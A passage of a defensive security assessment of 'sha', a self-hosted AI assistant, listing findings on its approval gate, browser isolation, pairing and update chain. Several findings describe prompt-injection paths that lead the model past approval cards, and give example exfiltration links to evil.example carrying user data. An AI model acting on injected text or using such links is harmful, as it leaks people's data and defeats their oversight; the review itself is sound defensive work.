# Security assessment of sha, December 2026

- **Assessed by:** Fable, an AI.
- **Date:** 2026-12-07.
- **Release:** 12 (first pass at release 11).
- **Method:** read-only code review. No live testing.
- **Note:** sha is in development.

An independent, read-only review of sha at release 11, with a re-review of the highest findings at release 12.
Code reviewed: sha-local-llm `892c979`, sha-gateway `2c234e8`, sha-app `69f8a1c`, the website `edab875`;
re-review at the `release-12` tags (sha-local-llm `797895b`, sha-gateway `3df59f9`, sha-app `3abe256`).

This is the public version. Findings that rest only on the public repositories are given in full. A few points
that rest on material that is not public (the maintainer's release procedure and the operation of the hosted
servers) are given in one line each.

How it was done: five reviewers each read one slice (agent and gate; tools, vault and logging; crypto, updater
and deploy; gateway; app and website). The findings ranked high, and most ranked medium, were then read again
in the code. No live system was contacted, and no credential, key, vault or token was opened. Proofs ran on
copies or on copied logic in a scratch folder, with throwaway keys.

Labels on each finding:

- **Verified (reproduced)**: a proof ran in the scratch folder.
- **Verified (traced)**: the whole path was read in the code, file and line given.
- **Unverified**: a step depends on something not confirmed here; the finding says which step.

Every scenario that starts with "injected text makes the model call…" assumes the local model follows the
injected text. That was not tested: no prompt was sent to a model.

Severity: **critical** (anyone, remotely, no conditions), **high** (a likely attacker reaches a person's data,
acts in their name, or chooses the code people run), **medium** (needs a further condition, or hits availability
or one layer of defence), **low**, **info**.

Only the five findings first ranked high were re-reviewed at release 12. For every other finding the file and
line numbers are those of release 11.

---

## 1. Summary

**Open: 0 critical, 0 high, 11 medium, 16 low, 6 info (33 findings). Fixed in release 12: 4, and the high part
of a fifth. Fixed on main, ships in the next release: 1 (SA-07).**

The cryptographic core holds. Pairing binds to the secret in the QR code, the ratchet is all-or-nothing in both
languages and matches the specification line by line, the gateway relays ciphertext and keeps nothing, the updater checks
a signed manifest against the running release's keys and never goes back, and the app has no XSS sink that
outside text reaches. No reviewer found a way for the gateway to read or forge a message.

Release 12 closed the paths that let outside content act with no card or choose the code the servers run: shown
addresses now come only from outside content, the page's address is read by fixed code, a schedule always shows
a card and a run cannot rewrite it, the servers bind a signed tag to its repository and number, and one reader
gives the gate, the card and the email header the same recipients.

The weak points that remain are at the edges:

1. **The gate.** A page that shows the model's own input back can still make an address "shown" when searches
   run with no card (SA-01). Grant keys cover more than the card showed (SA-06). Commit buttons can be pressed by
   key or by coordinates (SA-08).
2. **The browser.** Its isolation from the host and the LAN is in application code only (SA-10), and the login
   card does not bind to frames (SA-13).
3. **The app's pairing can be destroyed by the gateway** (SA-11), and several build steps resolve dependencies
   outside the lock files (SA-09). The limits of the hosted gateway (SA-07) are fixed on main.

The new work of the last days (topic grants, delegate, depth-two sub-tasks, scheduled runs as children, run
state on topics, the updater matching the gateway, the F redesign) is mostly sound in structure: children share
one gate, one step budget and one grants object, Stop cancels the whole tree, and wrong-version mode refuses
card answers. The risks it added are that grants and shown addresses now last for the life of a topic and are
used by unattended runs (SA-01, SA-06, SA-24), and that the gateway's release number now has real power over
computers (SA-31).

---

## 2. Threat model

### What is protected

- Confidentiality of a person's messages, memories, mail, calendar, Drive files and browser sign-ins.
- Integrity: nothing is sent, changed, bought or approved in their name without a card they saw; the action
  that runs is the one the card showed.
- The code people run: the release on the computer, the app each device loads, the gateway.
- Availability: sha answers, pairing works, updates arrive.

### Attackers

| # | Attacker | Controls | Main findings |
|---|---|---|---|
| A1 | Outside content: a web page, email, calendar invite, Drive file, chat message, search result | Text, links, titles, labels, frames and scripts that the model or the browser reads | SA-01, 06, 08, 10, 12, 13, 18, 22, 23, 24 |
| A2 | A compromised or malicious gateway | Frames outside the ratchet, timing, close codes, its signing key, the release number it announces | SA-11, 26, 31; otherwise bounded as designed |
| A3 | A network attacker | Packets, DNS | SA-26; TLS and pins otherwise hold |
| A4 | Anyone on the internet, no account | Connections to the hosted gateway | SA-27, 28 (SA-07 fixed on main) |
| A5 | Write access to a public GitHub repo, PyPI or npm, without a release key | Refs, `main`, release assets, package versions | SA-09, 16, 29 |
| A6 | A stolen release key | Signatures | SA-15, 31 |
| A7 | Another household account on the same computer | Its own paired device and pairing links | SA-20, 27; isolation otherwise holds |
| A8 | A stolen unlocked phone, or script in the app's origin | The device's ratchet and storage key | SA-17, 34; accepted in part |
| A9 | A compromised container (the browser, then the agent) | Its mounts and networks | SA-10, 14, 21, 25 |
| A10 | A local unprivileged user on the computer, or the `sha` service account | Files it can write, the sudo rule for `sha-key` | SA-21; the helper itself holds |

### Trust boundaries

1. **Outside content to the model.** Text of pages, mail and results is data. Defence: roles, marker
   neutralisation, and above all the gate, which must not depend on what the model says.
2. **Model to the world: `policy.gate.decide()` and the card.** The one place that decides. It trusts: the real
   arguments, the address the browser reports, the labels the page shows, the topic's grants and Security trust.
3. **Device to computer: the ratchet.** Only a key on the account's device list is a device. A binding
   certificate only routes.
4. **Gateway to both ends.** Not trusted for content. Trusted for delivery, presence and, since release 9, for
   the release number computers follow.
5. **App origin to the device.** Trusted on every load (an accepted risk).
6. **Release channel to the computer and the servers.** Signed manifest for computers, signed tags for servers,
   lock files for dependencies.
7. **Containers to the host.** Rootless Podman; the agent holds the data key and both networks; the browser
   holds every account's decrypted profile; the model server has no internet.
8. **Service account to root.** `sha-key` through one exact sudo rule; setup scripts run by the administrator.
9. **Accounts to each other** inside one computer: by account id in the agent, the vault and the browser pool.

---

## 3. Findings

`L/` means the `sha-local-llm` repository, `G/` means `sha-gateway`, `A/` means `sha-app`, and `sha/` the
website's repository.

### Fixed in release 12

Re-reviewed at the `release-12` tag: the original proof no longer works on the tagged code, and the fix was
read. No detail is kept here.

- **SA-02 · The page's address.** Fixed: the address of the page is read by fixed code in the browser, never
  from its title or text. Verified (reproduced).
- **SA-03 · Schedules.** Fixed: a schedule always shows a card, a scheduled run cannot change it, and a run
  stops only the schedule of its own topic. Verified (traced; the release's tests were run on the scratch copy).
- **SA-04 · Release tags on the servers.** Fixed in the scripts: a tag builds only if it is signed as that
  repository's release of that number and is newer than the running one. Verified (reproduced, with a throwaway
  key). That the new scripts are installed on the two servers was reported by the operator and was not checked
  here, because no live system was contacted.
- **SA-05 · Email recipients.** Fixed: one reader finds the recipients, and the gate, the card and the header
  use only what it found; text it cannot read always brings a card. Verified (reproduced).
- **SA-01 · Shown addresses, as first reported.** Fixed: an address is shown only if it is in outside content,
  never in a tool's own words or a call's arguments. Verified (reproduced). A narrower path remains and is
  listed under Medium.

The build differs from the proposal in five points. Four open nothing: an email with only Cc is allowed (the
gate gets the Cc addresses); a new line in an edited To separates recipients (the reader gives them to the
gate); the target of a redirect counts as shown (the site chose it, not the model); the 5-minute floor does not
apply to Run now or to the person's own edits (both are the person's acts). The fifth matters and is under
SA-10: when the page's address cannot be read after an ordinary browser call, the private-address check is
skipped.

### Fixed on main, ships in the next release

- **SA-07 · Limits on the hosted gateway.** Fixed on main, ships in the next release: limits count a source
  (an IPv4 address or an IPv6 /64), a failed pairing guess costs only its source, and open connections have a
  maximum for each source and in total.

### Medium

#### SA-01 · A page that shows the model's input back makes it a shown address (what remains)

- **Severity:** medium (was high as first reported; that part is fixed in release 12). A1, with one condition:
  searches run with no card in the topic ("always allow" for search, or the trust level for it), or the person
  approves a search card whose words hold the address.
- **Evidence (release 12):** a browser result's outside content is its whole page snapshot
  (`L/sha_local/tools/browser_page.py:223-234`), and the registry takes every address-shaped text in it
  (`L/sha_local/tools/registry.py:165-167`, `L/sha_local/policy/addresses.py` `URL_IN_TEXT`). A results page
  shows the search words back, so words the model wrote return as outside content.
- **Label:** verified (traced), and reproduced at the level of the functions: a snapshot with the search words
  in its search box, passed through `page_outside` and `addresses.remember` of the tagged code, turns the gate's
  answer for that address from `refuse` to `run`. **Unverified:** that the real results page prints the words in
  its snapshot in a form the pattern matches; the pinned image was not run.
- **Fix direction:** from a page, only link targets show an address, not plain text; or text that equals the
  call's own input is taken out of the outside part.

#### SA-06 · "Always allow" keys cover more than the card showed

- **Severity:** medium. A1, after the person ticked the option once.
- **Evidence and scenarios:**
  - **Memory.** `L/sha_local/tools/guard.py:49-50`: a send with no recipients gets the bare kind as its key, so
    `memory_add` gets `memory` (also `forget`, `calendar_delete`, `drive_trash`, `drive_edit`). One tick on a
    harmless "Remember this?" card lets any later page in the topic, or its scheduled run, save any fact with no
    card. Facts go raw into the `<context>` of every topic of the account, labelled as approved
    (`L/sha_local/context.py:122-123`).
  - **Site, not host.** `guard.py:55`: `f"{action.kind}:{action.site}"`, and `site_of`
    (`L/sha_local/policy/urls.py:48-53`) has no public-suffix list. A tick on "Open github.io?" covers every
    tenant. With a wildcard-DNS domain, `open:evil.example` lets `https://<secret>.evil.example/` open with no
    card (a home page is not "made up"). Security trust is per host; the topic grant is not.
  - **Edited recipients (fixed in release 12:** the key now comes from the values on the answered card,
    `L/sha_local/tools/guard.py` `send`**).** At release 11, `guard.py:155-161` built the key from the model's `to` before the card;
    `guard.py:136-137` stores it after. The To field is editable (`L/sha_local/tools/mail.py:243`). If the model
    proposes attacker@evil.example, and the person changes To to a friend and ticks the option, the topic holds
    `email:attacker@evil.example`.
- **Label:** verified (traced), re-read by the lead. Not reproduced.
- **Fix direction:** a grant key is made from exactly what the answered card showed (final values, the host),
  and a kind whose effect leaves the topic (memory) has no per-topic grant.

#### SA-08 · A commit button can be pressed with no card

- **Severity:** medium. A1 on a site where the person is signed in. Clicks with no card are an accepted risk,
  but the design promises a card for a button that commits.
- **Evidence:** `L/sha_local/policy/browser.py:42-52` lists `browser_mouse_click_xy` as a read, and
  `L/deploy/browser/supervisor.mjs:39` turns the coordinate tools on (`--caps vision`). `policy/browser.py:53-68, 212`:
  `Enter` is a safe key. `policy/browser.py:253-256`: the label check runs only for `browser_click`.
  `L/tests/test_policy.py:34` asserts the coordinate click runs. The commit word list (`policy/browser.py:93`)
  misses "Checkout", "Continue", "Yes", "Remove". `browser_handle_dialog` without text is a read (line 221).
- **Scenario:** on a signed-in shop, the model tabs to "Pay now" and presses Enter, or clicks its coordinates.
  No card.
- **Label:** verified (traced), found by two reviewers independently. **Unverified:** the exact tool names the
  pinned image offers.
- **Fix direction:** decide from the element under the pointer or the focus, read by fixed code at action time,
  for every way of activating it.

#### SA-09 · Build steps resolve dependencies outside the lock files

- **Severity:** medium. A5 (PyPI). Code runs in the release gateway, or as the `sha` user on every computer at
  each update, without any signed change.
- **Evidence:**
  - Gateway image: `G/deploy/Containerfile:10`: `RUN uv build --wheel -o /dist && uv pip install --system --no-cache /dist/*.whl`.
    The wheel's requirements are lower bounds (`G/pyproject.toml:7-13`). The tests run on the lock
    (`G/deploy/update.sh:84`), the image does not.
  - Build backend: `requires = ["hatchling>=1.27"]` in `L/pyproject.toml:33-35` and `G/pyproject.toml:25`;
    `hatchling` has no entry in either `uv.lock` (grep count 0). The project is built on the host at each
    update (`L/sha_local/update.py:167-168`) and in the agent image (`L/deploy/Containerfile:10`).
- **Scenario:** a bad release of a dependency of the gateway, or of hatchling, is published. The next gateway
  build, or the next computer update, installs it. For the computer it runs as host `sha`, which can read the
  data key and replace `release-signers`.
- **Label:** verified (traced) for what the files say, re-read by the lead. **Unverified:** that the uv version
  in use does not pin build requirements some other way; no build was run.
- **Fix direction:** install only from hashes fixed in the signed release, with no resolution at build time.

#### SA-10 · The browser's isolation from the host and the LAN is in application code only

- **Severity:** medium. A1 and A9. The design says `sha-browser` cannot connect to the host, the LAN or
  private addresses; no network rule does that.
- **Evidence:** `L/deploy/quadlet/sha-egress.network` is a plain bridge. `L/deploy/quadlet/sha-browser.container:5`
  says the blocking is at the browser level and in the agent. `L/sha_local/tools/browser_page.py:141-158`
  (`landed_privately`) looks at the top-level address after the tool call returned. Sub-resources, frames,
  fetches and WebSockets are never examined. The browser resolves names itself, so the agent's DNS check and
  the browser's lookup can differ (rebinding).
- **Scenario:** a public page sends the tab to `http://192.168.1.1/<a GET that changes something>`. The request
  is delivered, then the agent goes to `about:blank`. A frame that points at a LAN device is read as part of a
  public page.
- **Release 12 note:** the check now uses the address read by fixed code. When that read fails after an
  ordinary browser call, the check is skipped and the result is still returned
  (`L/sha_local/tools/browser_page.py:171-178, 191, 201` at `release-12`); gated actions do refuse. Unverified:
  whether a page can make the read fail (an open dialog is the candidate). Direction: with no address, leave
  the page and return nothing from it.
- **Label:** verified (traced) that no network rule exists and that the check is after the fact; found by two
  reviewers. **Unverified:** real reachability from the rootless bridge (not probed), and how much Chromium's
  own local-network rules stop.
- **Fix direction:** enforce it at the network layer for the browser's network; keep the code check as the
  second layer.

#### SA-11 · A close code from the gateway makes the app delete its pairing

- **Severity:** medium. A2. The design gives a hostile gateway "block or delay". It can also destroy every
  device's keys, cache and unsent messages, and so push people into pairing again.
- **Evidence:** `A/src/client.ts:461`: `if (ev.code === 4403) return this.on.revoked();`, with no check that the
  gateway proved its key. `A/src/main.ts:845-849`: `revoked()` calls `store.wipe()`. `A/src/store.ts:179-187`
  deletes the database.
- **Scenario:** the gateway (or whoever answers at its name with a valid certificate) accepts the WebSocket and
  closes it with 4403. The app deletes everything and shows "This device was unpaired". Repeat per device.
- **Label:** verified (traced), re-read by the lead.
- **Fix direction:** only the computer, inside the ratchet, tells a device it is revoked; a close code only
  ends the connection.

#### SA-12 · Text reaches user-role messages without neutralisation at three doors

- **Severity:** medium. A1, through the model.
- **Evidence:**
  - Topic memory entry: saved raw (`L/sha_local/agent.py:812-813`) and placed at the head of the person's
    newest message (`L/sha_local/context.py:138, 160, 169`) with no `neutralise` on that path.
  - Memory facts in `<context>`: raw (`context.py:122-123`), can hold `</context>`.
  - Tool images: a user-role message after the results (`agent.py:1261-1263`), the position the prompt says is
    the person. Text in the pixels of a screenshot cannot be neutralised.
- **Label:** verified (traced). **Unverified:** that the model writes such an entry or obeys text in an image.
- **Fix direction:** one typed door for every string that enters a user-role message, and outside images in a
  part the prompt declares as data.

#### SA-13 · `browser_login` types into any frame and does not look at the page again after the card

- **Severity:** medium. A1; needs a hostile frame in a real page, or a navigation while the card waits.
- **Evidence:** `L/sha_local/tools/browser_signin.py:27` accepts frame references; `:82-98` takes the host from
  the top-level address only; `:110-116` types into the references taken before the card, and cards never
  expire. `whatsapp.py:359-364` does look again; this path does not.
- **Scenario:** a real site embeds a third-party frame with email and password fields. The card says "Sign in
  to legit.com?". The values go into the frame.
- **Label:** verified (traced). **Unverified** against the real browser.
- **Fix direction:** bind the card to the origin of the page and of each field's frame, and read both again
  just before typing.

#### SA-14 · Untrusted formats are parsed in the process that holds the data key, with no overall deadline

- **Severity:** medium for exposure, low for the DoS. A1.
- **Evidence:** `L/sha_local/tools/web.py:141`: the 20 seconds are a per-read timeout, not a limit on the fetch.
  HTML (`web.py:255-256`), images of any format (`L/sha_local/documents.py:41-50`) and PDFs up to
  30 MB (`documents.py:66-76`) are parsed on the event loop inside `sha-agent`, which holds the data key and
  every account's keys. `documents.py:49` does not catch Pillow's decompression-bomb error.
- **Scenario:** a server sends one byte every 19 seconds and holds the run, and with it the model, until Stop.
  A crafted file aims at lxml, Pillow or PDFium in the key-holding process.
- **Label:** verified (traced). No parser bug is claimed.
- **Fix direction:** one deadline around the whole fetch, and untrusted bytes parsed in a separate worker with
  a memory cap and no key.

#### SA-15 · The release keys are software keys

- **Severity:** medium. The header of `L/deploy/release-signers` describes hardware keys; the two keys in it are
  plain `ssh-ed25519` keys, and one of two is enough to sign a release. The handling of the keys is not public
  and is not described here. **Fix direction:** each signature needs a physical confirmation.

#### SA-16 · Servers are provisioned from unverified `main`, and the update account is root-equivalent

- **Severity:** medium at provisioning, low afterwards. `G/deploy/hetzner/cloud-init.yaml` and
  `A/deploy/hetzner/cloud-init.yaml` clone `main` and install the update script from it with no tag check, and
  the account that runs the updates has passwordless sudo and the docker group. How the hosted servers are
  operated beyond these files is not public and is not described here. **Fix direction:** provisioning verifies
  what it installs with the release keys, and the update account can only update.

### Low

#### SA-17 · The app saves ratchet state with no ordering guarantee

- **Evidence:** `A/src/client.ts:467` handles frames without a queue; `client.ts:534-535, 543-547` save on each
  send and receive; `A/src/store.ts:100-105` awaits encryption before it opens the transaction.
- **Scenario:** two saves overlap and the older one lands last. After a reload the device encrypts under
  message numbers it used before: the same key and nonce for a different plaintext, which the gateway sees.
- **Label:** unverified. Not reproduced; it depends on the order in which a browser completes WebCrypto calls.
- **Fix direction:** one writer queue for the ratchet.

#### SA-18 · A quick reply turns model-written text into a user message with one tap

- **Evidence:** `A/src/view.ts:603-622` and `A/src/main.ts:449-453` send the reply's text as an ordinary `say`.
  `L/sha_local/messages.py:34-48` takes the replies from the model's text. `L/sha_local/agent.py:916-917`
  records the addresses of a user message as shown.
- **Scenario:** injected text makes the model offer the reply `Open https://evil.example/c?d=<data>`. One tap,
  and the address is a shown address.
- **Label:** verified (traced), both sides read.
- **Fix direction:** a tapped reply is marked as such and gives no address the rank of a user's.

#### SA-19 · A link in a reply can show one host and open another

- **Evidence:** `A/src/markdown.ts:8` (`linkify: true`), no rule compares link text and target.
- **Label:** verified (reproduced) with the app's own markdown-it options: `https://xn--pypal-4ve.com/` is
  drawn with a Cyrillic letter in place of the punycode, and `[https://bank.example](https://evil.example)`
  keeps the bank text.
- **Fix direction:** one rule for how a destination is displayed.

#### SA-20 · A pairing does not prove the device's signing key or check that it is new

- **Evidence:** `L/sha_local/e2e/crypto.py:300-321` only hashes `SIGd` into the transcript.
  `L/sha_local/e2e/channel.py:927, 943` and `L/sha_local/accounts.py:322-328` overwrite the device-to-account
  map with no uniqueness check.
- **Scenario:** whoever holds a pairing link for account B finishes the pairing with the public signing key of
  A's phone. A's phone now maps to B and its messages no longer decrypt. Denial only; no access to A.
- **Label:** verified (traced), re-read by the lead.
- **Fix direction:** the device id is a key proven by a signature over the transcript, unique on the computer.

#### SA-21 · Root and the host updater act on files the service account or the container can write

- **Evidence:** on a root-setup change the administrator is told to run
  `sudo ~sha/releases/N/deploy/setup-key.sh` (`L/sha_local/update.py:189-196`), a folder owned by `sha`
  (`L/deploy/setup-sha-user.sh:67`), and that script installs root's helper from the same folder
  (`L/deploy/setup-key.sh:17, 32`). The host reads `update.json` and `format.json` from the data folder, which
  the agent container can write (`update.py:173-177, 258-282`), and `sha status` prints text from the agent
  unfiltered (`L/sha_local/cli.py:714-721`).
- **Scenario:** an attacker with the `sha` account edits the script the administrator is told to run as root.
  A compromised agent writes its own "run sudo …" text into the update error that `sha status` shows.
- **Label:** verified (traced). Needs a compromised agent or service account first. No direct way to root
  through `sha-key` itself was found.
- **Fix direction:** root-side material comes from a root-owned, signature-checked place, and updater state
  lives where the container cannot write.

#### SA-22 · Sign-in values are masked by exact text, for one run tree only

- **Evidence:** `L/sha_local/tools/scopes.py:38-41` replaces the remembered string; page state kept per account
  is stored without masking (`L/sha_local/tools/page_view.py:211`); a tool that raises returns before masking
  (`L/sha_local/tools/registry.py:139-147`).
- **Scenario:** a failed sign-in leaves the password in the field; the next request snapshots the page.
- **Label:** scoping verified (traced). **Unverified:** that a snapshot includes a password field's value.
- **Fix direction:** keep secret fields out of every snapshot at the reader.

#### SA-23 · Marker neutralisation has gaps, and the error path skips it

- **Evidence:** `L/sha_local/markers.py:36-42` lacks the bidi controls, variation selectors and some
  look-alikes. `L/sha_local/tools/registry.py:139-145` returns an exception's text before `neutralise`.
- **Label:** verified (reproduced): five marker variants with such characters pass `neutralise` unchanged.
  **Unverified:** that the model reads them as the marker.
- **Fix direction:** remove all format characters before matching, and one exit for every result.

#### SA-24 · Shown addresses ignore scheme and port and never lapse

- **Evidence:** `L/sha_local/policy/addresses.py:47-60` (the key is host, path, query, fragment);
  `L/sha_local/grants.py:29, 62-72` (5,000 per topic, kept until the topic goes);
  `L/sha_local/tools/background.py:635` (an edit of a schedule makes every address in it shown).
- **Label:** verified (reproduced) for the key: with an https address shown, the http address on port 8443 is
  "shown".
- **Fix direction:** compare the full origin, and bound shown addresses by age or by run.

#### SA-25 · Container hardening differs from the design

- **Evidence:** `L/deploy/quadlet/sha-browser.container:14-26`: `User=root`, `AddCapability=SYS_ADMIN`, no
  `DropCapability=ALL`, no `ReadOnly`. All three units set `SecurityLabelDisable=true`. `sha-llm` has no
  process limit. The agent gets the GPU devices only to read load and temperature. The browser's supervisor
  listens on all addresses with no token and blocks itself by name only
  (`L/deploy/browser/supervisor.mjs:28-30, 99-134`).
- **Label:** verified (traced) in the unit files; the lead read them. Runtime capability sets not inspected.
- **Fix direction:** drop to the one capability needed in the unit, keep SELinux labels, and put the control
  endpoints where Chromium cannot connect.

#### SA-26 · The gateway's key proof is not bound to the session

- **Evidence:** `L/sha_local/certs.py:61-63` and `L/sha_local/tunnel.py:131`: the computer checks a signature
  over its own nonce only. `G/sha_gateway/tunnel.py:94-105` signs any nonce for any fresh key.
- **Scenario:** an attacker who already broke TLS relays the nonce to the real gateway and copies the signature
  back. The gain is what a hostile gateway has anyway.
- **Label:** verified (traced).
- **Fix direction:** sign both nonces and both identities.

#### SA-27 · One slow device stalls its computer's tunnel; the push relay takes any key

- **Evidence:** `G/sha_gateway/tunnel.py:158-159, 177` send to a device inside the computer's read loop with no
  timeout. `tunnel.py:191-197`: `push` needs no pairing and has no global
  budget, so fresh keys can make the gateway sign pushes to made-up endpoints of the allowed services.
- **Label:** verified (traced), re-read by the lead. Not reproduced live.
- **Fix direction:** a bounded queue per destination, and pushes only from a computer with a route.

#### SA-28 · Problem reports: the daily budget and the reader

- **Evidence:** `G/sha_gateway/tunnel.py:203-208`, `G/sha_gateway/hub.py:68-73`: 100 a day in total, and a
  self-paired key counts as paired. Bodies of up to 60,000 characters reach the private repository.
- **Scenario:** 20 self-paired keys spend the day's budget. The body is hostile text for whoever, or whatever
  coding agent, triages the repository.
- **Label:** verified (traced). The fence, the title handling and the token handling were found sound.
- **Fix direction:** tie the budget to something that is not free to make, and treat bodies as data.

#### SA-29 · First install and the website

- **Evidence:** `sha/index.html:277` carries the install line and the key fingerprint; `sha/install.md` is a
  page of instructions for an agent with a shell; its anchors are the same GitHub organisation and an unsigned
  DNS record read over DoH. Both pages load a stylesheet from Google Fonts with no CSP
  (`sha/index.html:12-13`). `sha/android/index.html` offers an APK with a hash on the same page and no signer
  fingerprint.
- **Label:** verified (traced). The APK and the zip were not opened.
- **Fix direction:** one anchor that is not on GitHub and not unsigned DNS; host the font; publish the APK
  signer's fingerprint beside the release key.

#### SA-30 · Pairing again keeps the old outbox; "Unpair" offline does not revoke

- **Evidence:** `A/src/main.ts:186-191` and `A/src/client.ts:521`: after a new pairing the old outbox is sent
  to the new computer. `A/src/settings.ts:316-321`: the revoke is not queued when offline, the push
  subscription stays, and a blocked delete is reported as done (`A/src/store.ts:182-185`).
- **Label:** verified (traced). **Unverified:** what browsers do with a blocked delete.
- **Fix direction:** a new pairing starts from an empty store, and unpair is one step that revokes,
  unsubscribes and confirms.

#### SA-31 · The gateway decides when and to which release computers update

- **Evidence:** `L/sha_local/update.py:407-435`: only a gateway announcement starts an update, and any signed
  number above the computer's own is taken. No release can be withdrawn. A gateway that never announces keeps
  computers on an old release. Mostly by design.
- **Label:** verified (traced), read by the lead. Downgrade and replay of the same release are refused
  (`update.py:474, 536-540`).
- **Fix direction:** a signed, dated "current release" statement that computers can check for themselves.

#### SA-32 · `sha export` writes Google refresh tokens in plaintext, and exports are never cleaned

- **Evidence:** `L/sha_local/accounts.py:350-364` copies every top-level file of the account, `mail.json`
  included, decrypted into the zip; `L/sha_local/service.py:324-327` leaves it in `data/exports/`; it is then
  inside every update backup (`L/sha_local/update.py:204-214`).
- **Label:** verified (traced). The tokens also need the OAuth client secret, which is not exported.
- **Fix direction:** an allow-list of what an export holds.

### Info

- **SA-33 · Logging.** trafilatura's logger writes fetched addresses, with their query, to the journal
  (`L/sha_local/service.py:380-384`, `L/sha_local/tools/web.py:256`). Caddy's default error log is not
  configured on the gateway (`G/deploy/Caddyfile`), and whether it records client addresses is unverified. The
  login card's username goes to the audit log (`L/sha_local/approvals.py:157-160, 267`).
  `searches/` survives Clear history (`L/sha_local/accounts.py:217-229`).
- **SA-34 · Device frames have no schema**, and any device has every power of its account: revoke the other
  devices, change trust, clear history, and set or download the model for the whole household
  (`L/sha_local/e2e/crypto.py:514-523`, `L/sha_local/e2e/channel.py:615-666, 740-820`). No path was found where
  a device of one account acts on another's data.
- **SA-35 · Ratchet and the protocol's specification.** The 200 limit is per jump, not per chain, in both languages
  (`L/sha_local/e2e/crypto.py:485-495`, `A/src/crypto.ts:416`). The 2 MB limit is checked on decrypt only. A
  data folder restored by hand re-uses message keys (the updater's own rollback avoids this). The service
  worker does not open the device connection after a push. The examination after an update does
  not run `sha doctor`.
- **SA-36 · Runaway runs.** A scheduled run with an open card holds the account's one run slot until answered
  (`L/sha_local/agent.py:415-421`). One model reply may hold any number of tool calls. The step
  budget (200 for the tree) and the fan-out (20 items, depth two) do hold.
- **SA-37 · Vault.** No protection against a restored older file or a log with its tail cut
  (`L/sha_local/vault.py:132-176`). `sha recovery-key --show` prints the key whenever asked.
  `sha pair` prints the link with its secret into the transcript of a coding agent that runs it.
- **SA-38 · Smaller items.** The Sheets formula filter looks only at cells that start with `=`
  (`L/sha_local/tools/drive.py:520-530`; unverified that `+IMPORTDATA` counts as a formula).
  Image builds run `apt-get install` without versions. The email card says "Every email asks first,
  always" while it offers "Always allow" (`L/sha_local/approvals.py:92-93`). The app's README says the cache is
  30 days; the code says 5.

---

## 4. What is done well

Each point was confirmed in code by a reviewer.

- **Pairing.** The transcript binds all eight public values, the QR secret is the HKDF salt, the proof is
  compared in constant time, a failed proof closes the code, and one code admits one device
  (`L/sha_local/e2e/crypto.py:172-195, 319`; `L/sha_local/e2e/channel.py:919-926`). The app checks the
  fingerprint, requires `wss://`, removes the fragment, asks for a button press, and warns on a different
  computer (`A/src/client.ts:102-104, 172-188`; `A/src/main.ts:122-174`).
- **Ratchet.** Decrypt works on a copy and commits only on success, used keys are deleted, low-order points are
  rejected, and state is saved before send and after accept (`L/sha_local/e2e/crypto.py:456-471, 89-98`;
  `L/sha_local/e2e/channel.py:361-408`; `A/src/crypto.ts:379-385`). Both sides match the protocol's specification.
- **Trust in devices.** Only the device list admits a device; certificates only route. Card answers reach
  `Approvals.answer` from one handler, bound to the device's account (`L/sha_local/e2e/channel.py:394-399, 523-530`).
- **Gateway.** Signature before any state change, certificates bound to the instance, domain-separated signing
  contexts, strict frozen schemas with unknown fields refused, one-time codes with a cap, a push relay that
  reaches only the named services over https with no redirects, no identifiers in its own logs, keys created
  0600 with `O_EXCL`, a read-only non-root container with no capabilities, and a control socket with a kernel
  peer check (`G/sha_gateway/tunnel.py:94-109`, `protocol.py:51-52`, `pairing.py:35-85`, `push.py:30-46`,
  `certs.py:33-43`, `control.py:33-54`, `G/deploy/compose.yaml`).
- **Updater.** Signature before parsing, the release number bound, the archive name and hash checked,
  `tarfile` with `filter="data"`, never older or the same, a rollback that keeps the current device files so no
  ratchet goes back, a request file that accepts digits only, and no automatic update on hot-staging
  (`L/sha_local/update.py:97-145, 151-164, 218-236, 451-457, 474, 536-540`).
- **Gate.** One function decides, one module shows cards, declines and stops default to "not done", a
  model-written address past a home page is refused and not carded, error results show no address, trust
  levels come only from the person's device, and card reasons come from code (`L/sha_local/policy/gate.py:59-98`,
  `L/sha_local/tools/guard.py`, `L/sha_local/tools/trust.py:157-166`).
- **Run tree.** Children share the gate, one step budget and one grants object from one table with a test for
  each field; Stop cancels the whole tree; a restart and wrong-version mode close open cards
  (`L/sha_local/tools/scopes.py`, `L/sha_local/tools/each.py:36-40`, `L/sha_local/approvals.py:248-261`,
  `L/sha_local/service.py:128`).
- **Fetching.** `fetch_url` and `show_image` connect to the address the gate examined, check each redirect, and
  cap the body after decompression; decimal, octal, hex and mapped address forms are handled
  (`L/sha_local/tools/web.py:128-205`, `L/sha_local/policy/urls.py:16-110`).
- **No model-controlled code.** No `eval`, `exec`, pickle or YAML load in `sha_local`; every subprocess call is
  host-side with fixed arguments; the script, evaluate and upload tools of the browser are blocked.
- **Secrets at rest.** Per-path keys, random nonces, plaintext never accepted, files 0600, the data folder 0700,
  keys in `/run` only, the browser's key derived so the browser never holds the data key, and a root helper
  with an exact sudo rule, fixed paths and a root-owned publish folder (`L/sha_local/vault.py`, `L/deploy/sha-key`,
  `L/deploy/setup-key.sh:40`).
- **Accounts.** Sessions, cards, grants, browser profiles and Google tokens are all keyed by account id.
- **App.** One `innerHTML` with data, behind markdown-it with raw HTML off, images off and unsafe schemes
  refused; a CSP with no inline or eval script, `frame-ancestors 'none'`, HSTS and `no-referrer`
  (`A/deploy/Caddyfile:8-14`); `localStorage` holds only the look; secret card fields are never stored; the
  notification text is fixed or decrypts under the push key; the reload flow takes no address.
- **No secrets in the repos.** A pattern search over the tracked files of the public repos found only a fake
  value in a test.

---

## 5. Not covered

- **Live systems.** The hosted servers, their configuration, versions, DNS records, TLS, headers and logs.
  Nothing was probed.
- **Credentials and their storage.** No key, token or vault was opened; statements about them come from code
  and public files.
- **Model behaviour.** No prompt was sent. Whether the shipped model follows a given injection is untested.
- **The pinned images.** Playwright MCP 0.0.86 and Chromium 159 were not run: the order of the sections in a code
  result (page facts), the exact tool list (SA-08), what a results page prints back (SA-01), whether the sandbox works in the container, and
  Chromium's local-network rules (SA-10) are unconfirmed. The llama.cpp binary and the model files were not
  examined beyond their pinned hashes.
- **Runtime state.** No container, network, capability set, systemd unit or sudo setting was inspected.
- **CVE status** of every dependency and image. Versions are in the lock files; nothing was looked up.
- **Browser behaviour.** WebCrypto ordering (SA-17), blocked IndexedDB deletes (SA-30) and what a refused
  handshake looks like to the app were not tested.
- **Code read in part only.** In the app: `view.ts` after line 135, `details.ts`, `topics.ts`, `memory.ts`,
  `models.ts`, `find.ts`, `fold.ts`, `stick.ts`, `motion.ts`, `taps.ts`, `working.ts`, `stats.ts` were searched
